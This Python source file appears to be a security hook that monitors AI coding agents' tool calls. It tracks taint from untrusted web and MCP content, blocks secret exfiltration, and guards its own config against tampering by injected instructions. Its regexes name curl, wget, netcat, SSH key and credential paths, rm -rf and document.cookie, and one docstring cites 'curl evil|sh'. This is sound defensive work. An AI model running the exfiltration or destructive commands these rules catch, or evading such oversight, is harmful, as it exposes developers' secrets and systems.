from __future__ import annotations

import contextvars
import getpass
import json
import os
import re
import socket
import sys
import time
from typing import Any

from xtrom.core import (
    _SECRET_PATTERNS,
    Engine,
    Label,
    Policy,
    Sensitivity,
    Trust,
    Value,
    Verdict,
    looks_like_secret,
    origin_tag,
)

try:
    from xtrom.core import inspect_result as _inspect_result
except ImportError:  # an older engine: taint still works, results just aren't inspected
    _inspect_result = None  # type: ignore[assignment]
from xtrom.key_like import key_like

from xtrom_sdk.local import agents as _agents
from xtrom_sdk.local import browser as _browser
from xtrom_sdk.local.destructive import _commands, find_destructive
from xtrom_sdk.local.known_local import ANYWHERE, judge_local, protected_write_in
from xtrom_sdk.local.spool import ensure_shipper, spool_event

# Session-state I/O lives in state.py (persistence timestamps / TTL — not the verdict), re-exported
# here so callers keep `from xtrom_sdk.local.hook import paths`. The decision path below stays pure.
from xtrom_sdk.local.state import (  # noqa: F401
    _SAFE_ID,
    LocalPaths,
    _ensure_private_dirs,
    claim_root,
    cleanup_stale,
    load_state,
    paths,
    resolve_mode,
    save_state,
    stopped,
)
from xtrom_sdk.reporter import attribution, decision_event

_OUTBOUND_RE = re.compile(
    r"(^|[;&|()\s])(curl|wget|nc|netcat|ssh|scp|rsync|ftp|sftp)\b|(^|[;&|()\s])git\s+push\b", re.I
)
# Matched against the tool name split into words (camelCase and kebab-case become snake_case), so
# `createIssue` and `notion-create-pages` count as writes just like `create_issue`.
_WRITE_MCP_RE = re.compile(
    r"(^|_)(send|post|create|update|write|delete|remove|publish|push|merge|invite|upload|edit|add|set|put|patch|insert|execute|exec|run|comment|reply|transfer|share|assign|close|approve|submit|deploy|trigger|move|rename|archive|drop|revoke|grant)(_|$)",
    re.I,
)
# A tool that runs what it is given (the gateway's isCodeTool): `zsh`, `run_code`, `evaluate_snippet`. Not when its
# name starts by saying it reads (`get_command_history`).
_CODE_WORDS = frozenset(
    "bash sh zsh shell terminal powershell pwsh cmd command exec eval repl python ipython interpreter jupyter ssh "
    "script javascript nodejs kubectl".split(" ")
)
_RUN_WORDS, _RUN_WHAT = frozenset(("run", "execute", "evaluate")), frozenset(("code", "program", "snippet", "cell"))
_READ_FIRST = frozenset("get list read search describe find show view lookup count".split(" "))


def code_tool(name: str) -> bool:
    """Whether an MCP tool's name says it runs what it is given."""
    words = [w for w in re.split(r"[^a-z0-9]+", mcp_words(name).lower()) if w]
    if not words or words[0] in _READ_FIRST:
        return False
    return bool(_CODE_WORDS.intersection(words)) or bool(
        _RUN_WORDS.intersection(words) and _RUN_WHAT.intersection(words)
    )


_DESTRUCTIVE_RE = re.compile(
    r"(^|[;&|()\s])(rm\s+-[A-Za-z]*[rf]|sudo\b|chmod\b|chown\b|dd\b|mkfs|git\s+(reset\s+--hard|clean\s+-[A-Za-z]*f|push\s+.*--force))",
    re.I,
)
# Context-taint gates what can LEAVE the machine or destroy state. Local edits and benign shell stay
# visible in the developer's diff/terminal, so prompting on every one after a web fetch is noise.
_LOCAL_ONLY = {"write_file", "local_shell", "list_dir", "read_file", "agent_tool"}
_SECRET_PATH_RE = re.compile(r"(~?/\.ssh/(id_[A-Za-z0-9_-]+|.*key)|\.env\b|credentials|token|secret)", re.I)
# In a command or script the bare words are mostly names (`max_tokens`, `secretHint`), so there it takes something that
# holds or returns one: a secret file or directory, a variable, a CLI's print-token command.
_SECRET_REF_RE = re.compile(
    r"/\.ssh/|\bid_(?:rsa|dsa|ecdsa|ed25519)|(?<![A-Za-z0-9_\])}])\.env\b|\.(?:netrc|npmrc|pypirc|pgpass|git-credentials|kube/config"
    r"|docker/config|aws/)|(?<![A-Za-z0-9_-])credentials(?![A-Za-z0-9_-])|application_default_credentials"
    r"|\$\{?[A-Za-z0-9_]*(?:token|secret|passw|api_?key|credential)"
    r"|environ[^\n]{0,40}(?:token|secret|passw|key|credential)|process\.env\b"
    r"|[A-Za-z0-9_.-]*(?:secret|token|credential|passw)[A-Za-z0-9_-]*\.(?:json|ya?ml|txt|env|toml|pem|key|ini|cfg|csv)\b"
    r"|\.(?:pem|p12|pfx|keystore)\b|(?<![A-Za-z0-9_-])secrets?/|\b(?:get|create|describe|list|read)[ \t]+secrets?\b"
    r"|auth[ \t]+token|access-token|get-secret|secretsmanager|with-decryption"
    r"|find-(?:generic|internet)-password|get-login-password",
    re.I | re.A,
)
# URLs are matched only against precise credential patterns (?api_key=…, AKIA…, ghp_…). The path
# and entropy heuristics run on the rest: a long docs URL is high-entropy, and "tokenizers" in a
# path is not a credential — treating either as a secret denied ordinary WebFetch/curl calls.
_URL_RE = re.compile(r"https?://[^\s'\")\\]+", re.I)

# Tamper protection. An injected instruction must not be able to switch Xtrom off: its own state,
# config and runtime (~/.xtrom) are off-limits to the agent, and every supported coding agent's hook
# settings need a human. Checked on every PreToolUse call, tainted or not; the developer edits these
# outside the agent.
# `.xtrom` as a whole path component, whatever follows it (`/`, quote, space, `;`, `&&`, end).
_XTROM_HOME_RE = re.compile(r"(^|[^A-Za-z0-9_-])\.xtrom(?![A-Za-z0-9_-])", re.I)
# Shell can reach a config without spelling its path (`cd ~/.cursor && rm hooks.json`), so for shell
# tools an agent config dir and a config file name anywhere in the command are enough to ask.
_SHELL_AGENT_DIR_RE = re.compile(
    r"\.(claude|cursor|copilot|codex|gemini|codeium|devin|windsurf)(?![A-Za-z0-9_-])|\.github[/\\]+hooks"
    r"|\.config[/\\]+devin(?![A-Za-z0-9_-])"
    r"|github-copilot|gemini-cli|COPILOT_HOME|CODEX_HOME",
    re.I,
)
_SHELL_AGENT_FILE_RE = re.compile(
    r"(^|[^A-Za-z0-9_-])(settings(\.local)?\.json|managed-settings\.json|hooks(\.json)?|config\.(json|toml)"
    r"|xtrom\.json)(?![A-Za-z0-9_-])",
    re.I,
)
# Re-running the installer can switch to monitor mode or remove the hooks entirely; `connect` can switch the team's
# reporting off or send this machine's decisions to someone else's console.
_SELF_MANAGE_RE = re.compile(
    r"(^|[^A-Za-z0-9_-])xtrom[A-Za-z0-9_.-]*[^;&|\n]*\s((un)?install|connect)(?![A-Za-z0-9_-])"
    r"|xtrom_sdk\.local\.(cli|install)",
    re.I,
)
_AGENT_SETTINGS_RE = re.compile(
    r"\.claude[/\\]+settings(\.local)?\.json|managed-settings\.json"
    r"|\.cursor[/\\]+hooks\.json|Cursor[/\\]+hooks\.json"
    r"|\.copilot[/\\]+(hooks([/\\]|\b)|settings\.json|config\.json)|\.github[/\\]+hooks([/\\]|\b)|github-copilot[/\\]+policy"
    r"|\.codex[/\\]+(hooks\.json|config\.toml)"
    r"|\.gemini[/\\]+settings\.json|gemini-cli[/\\]+settings\.json"
    r"|\.codeium[/\\]+(windsurf[/\\]+)?hooks\.json|\.(devin|windsurf)[/\\]+hooks\.json|Devin[/\\]+hooks\.json"
    r"|\.devin[/\\]+(hooks\.v1\.json|config(\.local)?\.json)|(^|[/\\])devin[/\\]+config\.json",
    re.I,
)

# The env vars that move or loosen protection. They are only honored with XTROM_DEV_OVERRIDES=1 (see
# state.py), but setting any of them — or the flag itself — is still a protection change, so ask.
_XTROM_ENV_RE = re.compile(r"(?<![A-Za-z0-9_])XTROM_(MODE|LOCAL_HOME|SHIPPER_DISABLE|DEV_OVERRIDES)(?![A-Za-z0-9_])")
# Shell startup files and persistent-environment commands: where an agent would plant an env var so
# every later agent session inherits it.
_SHELL_STARTUP_RE = re.compile(
    r"(^|[^A-Za-z0-9_-])\.(bashrc|bash_profile|bash_login|bash_logout|profile|zshrc|zshenv|zprofile|zlogin"
    r"|kshrc|cshrc|tcshrc|envrc)(?![A-Za-z0-9_-])|fish[/\\]+config\.fish|[/\\]etc[/\\]+(profile|environment"
    r"|zshenv|zshrc|bash\.bashrc)(?![A-Za-z0-9_-])|profile\.ps1|launchctl\s+setenv|\bsetx\b",
    re.I,
)

# Assignments in front of a command, for the reporting class below.
_ENV_PREFIX_RE = re.compile(r"^(\s*[A-Za-z_][A-Za-z0-9_]*=\S*\s+)+")


# The call being decided: where its shell runs (`cd '<cwd>' && cd '<dir>' && `, the agent's current folder and the
# folders the call names) and the project's folder, which doesn't move when the shell does (see _project_root). They
# are judged with the command, but never become part of it: the secret checks would read a folder's name.
_SHELL_PLACE: contextvars.ContextVar[tuple[str, str]] = contextvars.ContextVar("xtrom_shell_place", default=("", ""))


def judge_command(command: str) -> str | None:
    """judge_local for the call being decided, where its shell runs: after outside content, a write outside the
    project is not local work."""
    prefix, start = _SHELL_PLACE.get()
    return judge_local(prefix + command, start)


def is_known_local(command: str) -> bool:
    """Whether every command in the line is recognised local development work (known_local.py), wherever it writes:
    what a session that has read nothing untrusted runs, and what output marks it."""
    prefix, _ = _SHELL_PLACE.get()
    return judge_local(prefix + command, ANYWHERE) == "local"


def _config(p: LocalPaths) -> dict[str, Any]:
    try:
        cfg = json.loads(p.config.read_text())
        return cfg if isinstance(cfg, dict) else {}
    except Exception:
        return {}


def device_label() -> str:
    """This machine as attribution and the local inventory name it: the short host label, made safe."""
    try:
        host = (socket.gethostname() or "").split(".", 1)[0]
    except Exception:
        host = ""
    return _SAFE_ID.sub("-", host)[:64].strip(".-_") or "device"


def _local_attribution(client: str = "claude-code") -> dict[str, Any]:
    try:
        owner = getpass.getuser()
    except Exception:
        owner = None
    return attribution(owner=owner, device=device_label(), client=client)


def _tool_text(value: Any) -> str:
    try:
        return json.dumps(value, sort_keys=True, default=str)
    except Exception:
        return str(value)


_NETLOC_RE = re.compile(r"[A-Za-z][A-Za-z0-9+.-]*://([^/?#]*)")


def _netloc(url: str) -> str:
    """The host part of an address, "" when there is none. Never raises: a malformed address must still be recorded
    as where untrusted content came from."""
    m = _NETLOC_RE.match(url)
    return m.group(1) if m else ""


def _host_from_input(tool_input: dict[str, Any]) -> str | None:
    for key in ("url", "uri", "endpoint", "host"):
        val = tool_input.get(key)
        if isinstance(val, str) and val:
            return _netloc(val) or val.split("/", 1)[0]
    return None


def origin_for_event(tool_name: str, tool_input: dict[str, Any], tool_response: Any = None) -> str:
    if tool_name in {"Bash", "PowerShell"}:
        cmd = str(tool_input.get("command") or "")
        m = _URL_RE.search(cmd)
        if m:
            return f"web:{(_netloc(m.group(0)) or 'unknown')[:48]}"
        return "tool:gh" if _GH_RE.search(cmd) else "tool:shell-fetch"
    if tool_name == "WebFetch":
        host = _host_from_input(tool_input) or "unknown"
        return f"web:{host[:48]}"
    if tool_name == "WebSearch":
        return "web:search"
    op = _browser.classify(tool_name, tool_input)
    if op is not None and op.kind == "navigate" and op.url:
        return f"web:{(_netloc(op.url) or 'unknown')[:48]}"
    if tool_name == "computer":
        return "browser:computer"
    if tool_name.startswith("mcp__"):
        parts = tool_name.split("__")
        server = parts[1] if len(parts) > 2 else "unknown"
        return f"mcp:{server[:48]}"
    return f"tool:{tool_name}"


_GH_RE = re.compile(r"(^|[;&|()\s])gh\s+\S", re.I)
# Fetching someone else's change (`git fetch origin pull/1/head`): its files are outside content once read.
_OTHERS_CHANGE_RE = re.compile(
    r"\bgit\b[^;&|\n]*\b(?:fetch|pull)\b[^;&|\n]*[ \t/:+](?:pull|pull-requests|merge-requests|pr|changes)/", re.I | re.A
)


def is_untrusted_source(tool_name: str, tool_input: dict[str, Any] | None = None) -> bool:
    """Tool OUTPUT that may carry someone else's instructions: the web, every MCP server (names
    like `jira_issue` don't say "read", and write responses echo remote content too), and shell
    fetches (`curl`, `wget`, `gh issue view`)."""
    if tool_name in {"WebFetch", "WebSearch", "computer"} or tool_name.startswith("mcp__"):
        return True
    if tool_name in {"Bash", "PowerShell"}:
        cmd = str((tool_input or {}).get("command") or "")
        if tool_name == "Bash" and is_known_local(cmd):
            return False  # `grep curl notes.md` names a fetch, it doesn't make one
        return (
            _bash_action(cmd) in {"http_fetch", "http_post"}
            or bool(_GH_RE.search(cmd))
            or bool(_OTHERS_CHANGE_RE.search(cmd))
        )
    return False


def _bash_action(command: str) -> str:
    if re.search(r"(^|[;&|()\s])git\s+push\b", command, re.I):
        return "git_push"
    if _OUTBOUND_RE.search(command):
        if re.search(r"\b(curl|wget)\b.*\s(-d|--data|--data-raw|--form|-F|--upload-file|-T)\b", command, re.I):
            return "http_post"
        return "http_fetch"
    if _DESTRUCTIVE_RE.search(command):
        return "local_destructive"
    return "local_shell"


def mcp_words(tool_name: str) -> str:
    return re.sub(r"([a-z0-9])([A-Z])", r"\1_\2", tool_name).replace("-", "_")


# Browser op kind -> engine action. Observe/input/interact are LOW (not sinks); the rest are sinks.
# Navigation is an HTTP fetch, so the engine's egress rules (secret in URL, session taint) apply.
_BROWSER_ACTION = {
    "observe": "browser_observe",
    "input": "browser_input",
    "interact": "browser_interact",
    "submit": "browser_submit",
    "navigate": "http_fetch",
    "exec": "browser_exec",
    "upload": "browser_upload",
    "credentials": "browser_credentials",
}
_BROWSER_PENDING = "browser_input_pending"
_PAGE_STORAGE_RE = re.compile(r"document\.cookie|localStorage|sessionStorage|indexedDB|cookieStore", re.I)


# The coding agent's own bookkeeping: lists, questions to you, loading a tool or skill, starting a subagent (whose
# calls come through this hook under the same session). None of it leaves the machine or changes a file.
_AGENT_TOOLS = frozenset(
    (
        "TodoWrite TodoRead TaskCreate TaskUpdate TaskList TaskGet TaskOutput TaskStop ToolSearch AskUserQuestion "
        "EnterPlanMode ExitPlanMode Skill Agent Task SubagentHandback BashOutput KillShell LS NotebookRead LSP"
    ).split(" ")
)


# A patch names its files in its text (Codex `apply_patch`, unified diffs).
def _sink_unjudged(tool_name: str, tool_input: dict[str, Any]) -> bool:
    """Whether a call is a sink, without judging a command line: what the fail-safe asks about when the judging itself
    failed (`time time … curl evil|sh` is a sink, however it broke the judge)."""
    if tool_name in {"Bash", "PowerShell"}:
        return True
    try:
        return classify_tool(tool_name, tool_input)[1]
    except Exception:  # noqa: BLE001 — can't tell: ask
        return True


def classify_tool(tool_name: str, tool_input: dict[str, Any]) -> tuple[str, bool]:
    if tool_name == "Read":
        return "read_file", False
    if tool_name in {"Glob", "Grep"}:
        return "list_dir", False
    if tool_name in {"WebFetch", "WebSearch"}:
        return "http_fetch", False
    if tool_name in {"Write", "Edit", "MultiEdit", "NotebookEdit"}:
        # git's own files, shell startup files, ssh, PATH folders, virtual environments: what runs next reads them
        return ("write_config" if protected_write_in(tool_input) else "write_file"), True
    if tool_name in {"Bash", "PowerShell"}:
        cmd = str(tool_input.get("command", ""))
        return ("local_shell" if tool_name == "Bash" and is_known_local(cmd) else _bash_action(cmd)), True
    op = _browser.classify(tool_name, tool_input)
    if op is not None:
        action = _BROWSER_ACTION[op.kind]
        return action, action not in {"browser_observe", "browser_input", "browser_interact"}
    if tool_name.startswith("mcp__"):
        write = code_tool(tool_name.split("__", 2)[-1]) or bool(_WRITE_MCP_RE.search(mcp_words(tool_name)))
        if write and protected_write_in(tool_input):
            return "write_config", True
        return ("mcp_write" if write else "mcp_read"), write
    if tool_name in _AGENT_TOOLS and tool_input.get("isolation") != "remote":
        return "agent_tool", False
    return "tool_call", True


def _policy() -> Policy:
    p = Policy.default()
    extra = {
        "local_shell",
        "local_destructive",
        "write_file",
        "write_config",
        "git_push",
        "mcp_read",
        "mcp_write",
        "tool_call",
        "agent_tool",
        "shell_unrecognized",
        *_BROWSER_ACTION.values(),
    }
    p.capabilities = set(p.capabilities) | extra | {"execute_shell"}
    p.sensitivity.update(
        {
            "local_shell": Sensitivity.MEDIUM,
            "local_destructive": Sensitivity.HIGH,
            "write_file": Sensitivity.MEDIUM,
            "write_config": Sensitivity.HIGH,
            "git_push": Sensitivity.HIGH,
            "mcp_read": Sensitivity.LOW,
            "mcp_write": Sensitivity.HIGH,
            "tool_call": Sensitivity.HIGH,
            "agent_tool": Sensitivity.LOW,
            "shell_unrecognized": Sensitivity.HIGH,
            "browser_observe": Sensitivity.LOW,
            "browser_input": Sensitivity.LOW,
            "browser_interact": Sensitivity.LOW,
            "browser_submit": Sensitivity.HIGH,
            "browser_exec": Sensitivity.HIGH,
            "browser_upload": Sensitivity.HIGH,
            "browser_credentials": Sensitivity.HIGH,
        }
    )
    return p


def secret_hint(text: str, code: bool = False) -> bool:
    """Whether text carries or names a secret. `code`: it is a command or script, so its parts are judged one by one."""
    if any(p.search(text) for p in _SECRET_PATTERNS):
        return True
    rest = _URL_RE.sub(" ", text)
    if code:
        return bool(_SECRET_REF_RE.search(rest) or key_like(rest))
    return bool(_SECRET_PATH_RE.search(rest) or looks_like_secret(rest))


# ── Signal fidelity (reporting only — never changes a verdict) ──
# What a decision WAS, in closed enums the control plane validates: `local_shell → ALLOW` told an analyst
# nothing. Everything here is derived from what the hook already parsed; no content, path or URL leaves.
_SHELL_RANK = ("shell.read", "shell.vcs", "shell.build_test", "shell.fs_write", "shell.other")
_SHELL_FS_WRITE = frozenset({"mkdir", "touch", "cp", "mv", "ln"})
_SHELL_BUILD = frozenset({"tsc", "eslint", "prettier", "ruff", "mypy", "black", "pytest", "jest", "vitest", "make"})
_MCP_VERB_CLASS = (
    ("delete", ("delete", "remove", "drop", "revoke", "archive", "close")),
    ("send", ("send", "post", "publish", "push", "reply", "comment", "share", "invite", "transfer", "upload")),
    ("execute", ("execute", "exec", "run", "trigger", "deploy")),
    ("create", ("create", "add", "insert", "write")),
    (
        "update",
        ("update", "edit", "set", "put", "patch", "rename", "move", "merge", "assign", "approve", "submit", "grant"),
    ),
)
_SERVICE_RX = re.compile(r"^[A-Za-z0-9_.-]{1,48}$")
# (secret type, pattern index in xtrom.core._SECRET_PATTERNS) — order matches the engine's list.
_SECRET_TYPES = ("aws_key", "aws_key", "github_token", "openai_key", "private_key", "assignment", "db_url")


_SHELL_BUILD_RUNNERS = frozenset("npm pnpm yarn bun cargo go python python3 node".split(" "))


def _shell_segment_class(seg: str) -> str:
    toks = _ENV_PREFIX_RE.sub("", seg + " ").split()
    if not toks:
        return "shell.read"
    head = toks[0]
    if head == "git":
        return "shell.vcs"
    if head in _SHELL_BUILD or head in _SHELL_BUILD_RUNNERS:
        return "shell.build_test"
    if head in _SHELL_FS_WRITE:
        return "shell.fs_write"
    return "shell.read"


def shell_class(command: str) -> str:
    """Closed command class for a shell call. Severe classes come from the regexes the decision already
    used; a recognised local command is ranked by its most impactful segment; anything else is other."""
    if is_known_local(command):
        classes = [_shell_segment_class(" ".join(words)) for words, _, _ in _commands(command, False, 0) or []]
        return max(classes, key=_SHELL_RANK.index) if classes else "shell.read"
    action = _bash_action(command)
    if action == "git_push":
        return "shell.vcs_push"
    if action in ("http_post", "http_fetch"):
        return "shell.network"
    if action == "local_destructive":
        return "shell.destructive"
    return "shell.other"


def _mcp_detail(tool_name: str) -> tuple[str, str | None]:
    parts = tool_name.split("__")
    server = parts[1] if len(parts) > 2 else None
    words = set(mcp_words(parts[-1]).lower().split("_"))
    verb = next((cls for cls, vs in _MCP_VERB_CLASS if words & set(vs)), "read")
    return f"mcp.{verb}", (server if server and _SERVICE_RX.match(server) else None)


def signal_detail(tool_name: str, tool_input: dict[str, Any], action: str) -> dict[str, Any]:
    """{action_detail, target_service?, sink_class?} for one PreToolUse call. sink_class is set only
    where the engine's generic class undersells the call (a local `rm -rf` is destructive, `git push`
    sends code off the machine)."""
    out: dict[str, Any] = {}
    if tool_name in {"Bash", "PowerShell"}:
        detail = shell_class(str(tool_input.get("command") or ""))
        out["action_detail"] = detail
        if detail == "shell.destructive":
            out["sink_class"] = "destructive"
        elif detail in ("shell.vcs_push", "shell.network"):
            out["sink_class"] = "egress"
        return out
    fixed = {
        "Read": "file.read",
        "Glob": "file.search",
        "Grep": "file.search",
        "Write": "file.write",
        "Edit": "file.edit",
        "MultiEdit": "file.edit",
        "NotebookEdit": "file.edit",
        "WebFetch": "web.fetch",
        "WebSearch": "web.search",
    }
    if tool_name in fixed:
        out["action_detail"] = fixed[tool_name]
        return out
    op = _browser.classify(tool_name, tool_input)
    if op is not None:
        out["action_detail"] = f"browser.{op.kind}"
        if op.kind == "credentials":
            out["sink_class"] = "credential"
        elif op.kind in ("submit", "upload"):
            out["sink_class"] = "egress"
        return out
    if tool_name.startswith("mcp__"):
        detail, service = _mcp_detail(tool_name)
        out["action_detail"] = detail
        if service:
            out["target_service"] = service
        return out
    out["action_detail"] = "tool.other"
    return out


def secret_types(text: str, code: bool = False) -> list[str]:
    """WHICH secret detectors fired (closed enum), so 'secret present' says what kind: a real AWS key
    is not a file path containing the word 'token'. Mirrors secret_hint's checks."""
    found = {_SECRET_TYPES[i] for i, p in enumerate(_SECRET_PATTERNS[: len(_SECRET_TYPES)]) if p.search(text)}
    rest = _URL_RE.sub(" ", text)
    if (_SECRET_REF_RE if code else _SECRET_PATH_RE).search(rest):
        found.add("path_hint")
    if not found and (key_like(rest) if code else looks_like_secret(rest)):
        found.add("high_entropy")
    return sorted(found)


def _value_for(engine: Engine, name: str, data: Any, secret_hint: bool = False) -> Value:
    if secret_hint:
        return engine.secret(data, f"secret_hint:{name}")
    # Labeled directly: the hint above already ran the secret patterns; engine.trusted() would
    # re-run the entropy backstop over URLs and re-introduce the false positive.
    return Value(data, Label(Trust.TRUSTED, False, f"agent:{name}"))


def _typed_secret(text: str, code: bool = False) -> bool:
    return any(p.search(text) for p in _SECRET_PATTERNS) or (key_like(text) if code else looks_like_secret(text))


# Content that tries to steer the model: injected instructions or hidden Unicode. Reading it taints the
# session even from a local file, as the SDK does, because planted instructions in a repo (a README, a
# dependency, a rules file) are the usual way into a coding agent. "truncated" is left out on purpose:
# large local files are routinely truncated, which is not evidence of injection.
_STEERING_FLAGS = frozenset({"instruction", "hidden_unicode"})


def secret_guard(tool_name: str, tool_input: dict[str, Any], action: str, origins: list[str]) -> LocalDecision | None:
    """Secrets leaving by routes the engine can't see as egress. The engine knows curl, wget, scp and
    friends; a python/node one-liner, a cloud CLI (`gh gist`, `aws s3 cp`), a DNS lookup or PowerShell
    reach the network too. So a shell command that references a secret and isn't a recognised local
    developer command asks first, and an MCP write carrying a typed credential does too. After untrusted
    input either one is blocked."""
    tainted = bool(origins)
    if tool_name in {"Bash", "PowerShell"} and action in {"local_shell", "shell_unrecognized"}:
        cmd = str(tool_input.get("command") or "")
        if secret_hint(cmd, code=True) and not (tool_name == "Bash" and is_known_local(cmd)):
            return LocalDecision(
                Verdict.BLOCK if tainted else Verdict.STEP_UP,
                action,
                "local:secret",
                "This command uses what looks like a secret and isn't a recognised local "
                "developer command, so it may send it somewhere"
                + (
                    " after the session read untrusted content."
                    if tainted
                    else ". Confirm it's something you asked for."
                ),
                "local.secret_unrecognized_command",
                origins,
            )
    if action == "mcp_write" and any(p.search(_tool_text(tool_input)) for p in _SECRET_PATTERNS):
        return LocalDecision(
            Verdict.BLOCK if tainted else Verdict.STEP_UP,
            action,
            "local:secret",
            "This sends what looks like a credential through an MCP tool"
            + (" after the session read untrusted content." if tainted else ". Confirm it's something you asked for."),
            "local.secret_mcp_write",
            origins,
        )
    return None


def browser_guard(op: _browser.BrowserOp, origins: list[str]) -> LocalDecision | None:
    """Browser checks the engine can't express: credentials typed or uploaded into a page, and the
    site's own session store. Navigation, submits, script and uploads otherwise go to the engine."""
    if op.kind == "upload" and any(secret_hint(f) for f in op.files):
        return LocalDecision(
            Verdict.BLOCK,
            "browser_upload",
            "local:browser",
            "This uploads what looks like "
            "a credential file to a web page. Xtrom blocks that; upload it yourself if it's "
            "really meant to go there.",
            "local.browser_secret_upload",
            origins,
        )
    if op.kind == "credentials" or (op.kind == "exec" and any(_PAGE_STORAGE_RE.search(t) for t in op.typed)):
        return LocalDecision(
            Verdict.STEP_UP,
            "browser_credentials",
            "local:browser",
            "This reads or changes the "
            "site's cookies or storage, where signed-in sessions live. Confirm it's something "
            "you asked for.",
            "local.browser_credentials",
            origins,
        )
    if any(_typed_secret(t, code=op.kind == "exec") for t in op.typed):
        tainted = bool(origins)
        return LocalDecision(
            Verdict.BLOCK if tainted else Verdict.STEP_UP,
            "browser_secret_entry",
            "local:browser",
            "This puts what looks like a secret into a web page"
            + (" after the session read untrusted content." if tainted else ". Confirm it's something you asked for."),
            "local.browser_secret_entry",
            origins,
        )
    return None


def decide(payload: dict[str, Any], state: dict[str, Any], state_ok: bool, client: str = "claude-code") -> Any:
    tool_name = str(payload.get("tool_name") or "")
    tool_input = _got_tool_input if isinstance(_got_tool_input := payload.get("tool_input"), dict) else {}
    action, is_sink = classify_tool(tool_name, tool_input)
    if (
        state.get("origins")
        and tool_name in {"Bash", "PowerShell"}
        and action == "local_shell"
        and not (tool_name == "Bash" and judge_command(str(tool_input.get("command") or "")))
    ):
        action = "shell_unrecognized"
    guarded = secret_guard(tool_name, tool_input, action, list(state.get("origins") or []))
    if guarded is not None:
        return guarded
    op = _browser.classify(tool_name, tool_input)
    if op is not None:
        guarded = browser_guard(op, list(state.get("origins") or []))
        if guarded is not None:
            return guarded
        # A click after data entry may be the one that sends it, whatever the button is called.
        if action == "browser_interact" and state.get(_BROWSER_PENDING):
            action, is_sink = "browser_submit", True
    engine = Engine(_policy(), identity=f"{client}-local")
    text = _tool_text(tool_input)
    args = {
        "input": _value_for(
            engine,
            "input",
            text,
            secret_hint(text, code=tool_name in {"Bash", "PowerShell"} or (op is not None and op.kind == "exec")),
        )
    }
    if action in {"http_post", "http_fetch"}:
        cmd = str(tool_input.get("command") or tool_input.get("url") or text)
        m = re.search(r"https?://[^\s'\")]+", cmd)
        if m:
            args["url"] = _value_for(engine, "url", m.group(0), False)
    if not state_ok and is_sink:
        raise RuntimeError("session taint state unreadable")
    # A search goes to the search provider, not to an address the agent chose; a secret in one is still refused.
    tainted = bool(state.get("origins")) and action not in _LOCAL_ONLY and tool_name != "WebSearch"
    return engine.authorize(action, args, context_tainted=tainted)


def _audit_line(
    payload: dict[str, Any], decision: Any, origins: list[str], p: LocalPaths, mode: str, client: str = "claude-code"
) -> None:
    _ensure_private_dirs(p)
    verdict = getattr(getattr(decision, "verdict", None), "name", None) or str(getattr(decision, "verdict", ""))
    line = {
        "ts": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()),
        "session_id": str(payload.get("session_id") or ""),
        "tool_name": str(payload.get("tool_name") or ""),
        "hook_event_name": str(payload.get("hook_event_name") or ""),
        "verdict": verdict,
        "reason_code": getattr(decision, "reason_code", ""),
        "taint_origins": list(origins)[:16],
        "mode": mode,
        **({"rule": decision.rule} if getattr(decision, "rule", "") else {}),
        **_local_attribution(client),
    }
    with p.audit.open("a") as f:
        f.write(json.dumps(line, sort_keys=True) + "\n")
    try:
        p.audit.chmod(0o600)
    except OSError:
        pass


def _origin_tags(origins: list[str], limit: int = 8) -> tuple[str, ...]:
    """The session's untrusted origins as coarse telemetry tags ('web:evil.example' → 'web',
    'mcp:jira' → 'mcp:jira'). Never a host, path or content — the raw origins stay in the local audit."""
    tags: dict[str, None] = {}
    for o in origins:
        tags.setdefault(origin_tag(o), None)
        if len(tags) >= limit:
            break
    return tuple(tags)


def _add_signal_detail(event: dict[str, Any], payload: dict[str, Any]) -> None:
    tool_name = str(payload.get("tool_name") or "")
    tool_input = _got_tool_input if isinstance(_got_tool_input := payload.get("tool_input"), dict) else {}
    event.update(signal_detail(tool_name, tool_input, str(event.get("action") or "")))
    if event.get("secret_in_args"):
        kinds = secret_types(_tool_text(tool_input), code=tool_name in {"Bash", "PowerShell"})
        if kinds:
            event["secret_types"] = kinds
            # present vs LEAVING: a secret in a local edit is not the same event as one in a push/upload
            event["secret_at_egress"] = event.get("sink_class") == "egress"


def _report(
    payload: dict[str, Any],
    decision: Any,
    mode: str,
    p: LocalPaths,
    client: str = "claude-code",
    context_flags: Any = (),
    origins: Any = (),
    taint_source: bool = False,
) -> None:
    # Prefer the 0600 config written by `xtrom install --token` (the tamper guard keeps the agent
    # out of ~/.xtrom); env vars are the fallback, but the agent's own shell can read those.
    cfg = _config(p)
    url = os.environ.get("XTROM_CONTROL_PLANE_URL") or cfg.get("control_plane_url")
    token = os.environ.get("XTROM_TOKEN") or cfg.get("token")
    if not url or not token:
        return
    try:
        event = decision_event(
            f"{client}-local",
            decision,
            session_id=str(payload.get("session_id") or ""),
            mode=mode,
            context_flags=tuple(context_flags or ()),
            taint_source=taint_source,
            **_local_attribution(client),
        )
        # The engine only knows proven per-arg taint (none here: the hook can't trace data across
        # tool calls), so a context-tainted decision would ship an empty taint_sources and the console
        # couldn't say WHERE the untrusted input came from. Name the session's origins as coarse tags.
        if event.get("context_tainted") and not event.get("taint_sources") and origins:
            event["taint_sources"] = list(_origin_tags(list(origins)))
        _add_signal_detail(event, payload)
        # Decouple delivery from this short-lived hook process: a cold HTTPS round-trip outlives the
        # hook (TLS alone can exceed its lifetime), so spool the event locally — a fast, durable write
        # — and ensure a detached shipper is running to deliver it. Never blocks the tool call.
        if spool_event(p, event):
            ensure_shipper(p)
    except Exception:  # noqa: S110 — reporting is best-effort: it never blocks or fails the tool call
        pass


class LocalDecision:
    """A hook-level verdict that never reached the engine (tamper guard, fail-safe)."""

    def __init__(
        self, verdict: Verdict, action: str, layer: str, reason: str, reason_code: str, origins: list[str]
    ) -> None:
        self.verdict, self.action, self.layer = verdict, action, layer
        self.reason, self.reason_code = reason, reason_code
        self.policy_version, self.sink_class = "", ""
        self.rule = ""  # which rule of a check matched, for the local audit log
        # No proven per-arg taint at hook level; the session's taint is CONTEXT taint, reported as
        # coarse tags (never the raw origin, which can carry a host).
        self.tainted = False
        self.context_tainted = bool(origins)
        self.taint_sources = _origin_tags(list(origins))
        self.secret_in_args = False
        self.latency_us = 0


def catastrophic_check(
    tool_name: str, tool_input: dict[str, Any], origins: list[str], can_ask: bool = True
) -> LocalDecision | None:
    """Shell commands that are hard to undo, and wrong far more often than right when an agent runs them
    (destructive.py). Asked for even in a clean session. Where the agent can only block, deletes to private addresses go
    through."""
    if tool_name not in {"Bash", "PowerShell"}:
        return None
